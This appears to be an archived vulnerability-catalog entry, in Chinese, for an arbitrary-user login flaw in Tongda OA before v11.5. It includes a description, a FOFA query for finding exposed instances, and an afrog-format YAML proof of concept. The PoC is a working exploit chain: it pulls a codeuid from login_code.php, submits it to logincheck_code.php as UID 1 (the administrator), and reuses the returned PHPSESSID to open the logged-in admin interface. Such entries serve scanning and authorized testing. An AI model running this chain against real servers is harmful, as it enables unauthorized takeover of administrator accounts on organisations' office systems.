---
title: 'tongda-oa-logincode-any-user-login: 通达OA v11.5 login_code.php 任意用户登录'
cve: ''
severity: 高危
type: ''
vendor: 通达
product: 通达OA tongdao
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tongda-oa-logincode-any-user-login.yaml
biupoc_url: https://poc.biu.life/ti/2-VQNyfk7y-XWUcmVe5vp5ZwhNB38X99gZw-JRPfIT18Q7xzHFuxuXHhdW-VG8Pn8QXNopfirN1B850f7571yM_q7uyO0Oo6K4jZ8RRIPyxppdgLfnRaRnTrPedI4eNxEAWax2I
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E9%80%9A%E8%BE%BEOA-v11.5-login_code.php-%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95.md
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E9%80%9A%E8%BE%BEoa/%E9%80%9A%E8%BE%BEOA%20%3C%2011.5.200417%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E/
- https://l3yx.github.io/2020/04/27/%E9%80%9A%E8%BE%BEOA-%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E/
- https://peiqi.wgpsec.org/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.5%20login_code.php%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95.html
- https://m.freebuf.com/articles/web/234992.html
- https://www.cnblogs.com/BOHB-yunying/p/12833848.html
- https://blog.csdn.net/dust_hk/article/details/105751334
- https://zhuanlan.zhihu.com/p/136553411
- https://y4er.com/posts/tongda-fake-user/
- https://github.com/NS-Sp4ce/TongDaOA-Fake-User
- https://cn-sec.com/archives/1473077.html
- https://peiqi.wgpsec.org/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.5%20logincheck_code.php%20%E7%99%BB%E9%99%86%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.html
---

# tongda-oa-logincode-any-user-login: 通达OA v11.5 login_code.php 任意用户登录

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2-VQNyfk7y-XWUcmVe5vp5ZwhNB38X99gZw-JRPfIT18Q7xzHFuxuXHhdW-VG8Pn8QXNopfirN1B850f7571yM_q7uyO0Oo6K4jZ8RRIPyxppdgLfnRaRnTrPedI4eNxEAWax2I) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：通达OA tongdao
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

通达OA是一套办公系统。2020年04月17日, 通达OA官方在更新了一个v11版本安全补丁, 其中修复了一个任意用户伪造登录漏洞。 该漏洞类型为任意用户伪造，未经授权的远程攻击者可以通过精心构造的请求包进行任意用户伪造登录。影响版本通达OA 2017版通达OA版本 V11.X < V11.5fofa-query: app="TDXK-通达OA"

## PoC

```yaml
id: tongda-oa-logincode-any-user-login

info:
  name: 通达OA v11.5 login_code.php 任意用户登录
  author: daffainfo
  severity: critical
  verified: true
  description: |
    通达OA是一套办公系统。2020年04月17日, 通达OA官方在更新了一个v11版本安全补丁, 其中修复了一个任意用户伪造登录漏洞。 该漏洞类型为任意用户伪造，未经授权的远程攻击者可以通过精心构造的请求包进行任意用户伪造登录。
    影响版本
    通达OA 2017版
    通达OA版本 V11.X < V11.5
    fofa-query: app="TDXK-通达OA"
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.5%20login_code.php%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95.html
    - https://mp.weixin.qq.com/s/P-LC0fosKu0k7pCiBvQXPw
    - https://www.ngui.cc/el/1349776.html?action=onClick

rules:
  r0:
    request:
      method: GET
      path: /ispirit/login_code.php
    expression: response.status == 200 && response.body.bcontains(b'"codeuid":') && response.body.bcontains(b'"authcode":') && response.headers["content-type"].contains("text/html")
    output:
      search2: '"\"codeuid\":\"(?P<codeuid>.*?)\"".bsubmatch(response.body)'
      codeuid: search2["codeuid"]
  r1:
    request:
      method: POST
      path: /logincheck_code.php
      body: |
        CODEUID=_PC{{codeuid}}&UID=1
    expression: response.status == 200 && response.body.bcontains(b'"status":1')
    output:
      search: '"Set-Cookie: PHPSESSID=(?P<phpsessid>.*?)\n".bsubmatch(response.raw_header)'
      phpsessid: search["phpsessid"]
  r2:
    request:
      method: GET
      path: /general/index.php?isIE=0&modify_pwd=0
      headers:
        Cookie: PHPSESSID={{phpsessid}}
    expression: response.status == 200 && response.body.bcontains(b'loginUser') && response.body.bcontains(b'uid:') && response.body.bcontains(b'user_id:') && response.body.bcontains(b'user_name:')
expression: r0() && r1() && r2()
```

独立文件：[`pocs/2025/2025_tongda-oa-logincode-any-user-login-通达oa-v11-5-login-code-php-任意用户登录.yaml`](../../pocs/2025/2025_tongda-oa-logincode-any-user-login-通达oa-v11-5-login-code-php-任意用户登录.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tongda-oa-logincode-any-user-login.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E9%80%9A%E8%BE%BEOA-v11.5-login_code.php-%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95.md
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E9%80%9A%E8%BE%BEoa/%E9%80%9A%E8%BE%BEOA%20%3C%2011.5.200417%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E/
- https://l3yx.github.io/2020/04/27/%E9%80%9A%E8%BE%BEOA-%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E/
- https://peiqi.wgpsec.org/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.5%20login_code.php%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95.html
- https://m.freebuf.com/articles/web/234992.html
- https://www.cnblogs.com/BOHB-yunying/p/12833848.html
- https://blog.csdn.net/dust_hk/article/details/105751334
- https://zhuanlan.zhihu.com/p/136553411
- https://y4er.com/posts/tongda-fake-user/
- https://github.com/NS-Sp4ce/TongDaOA-Fake-User
- https://cn-sec.com/archives/1473077.html
- https://peiqi.wgpsec.org/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.5%20logincheck_code.php%20%E7%99%BB%E9%99%86%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.html
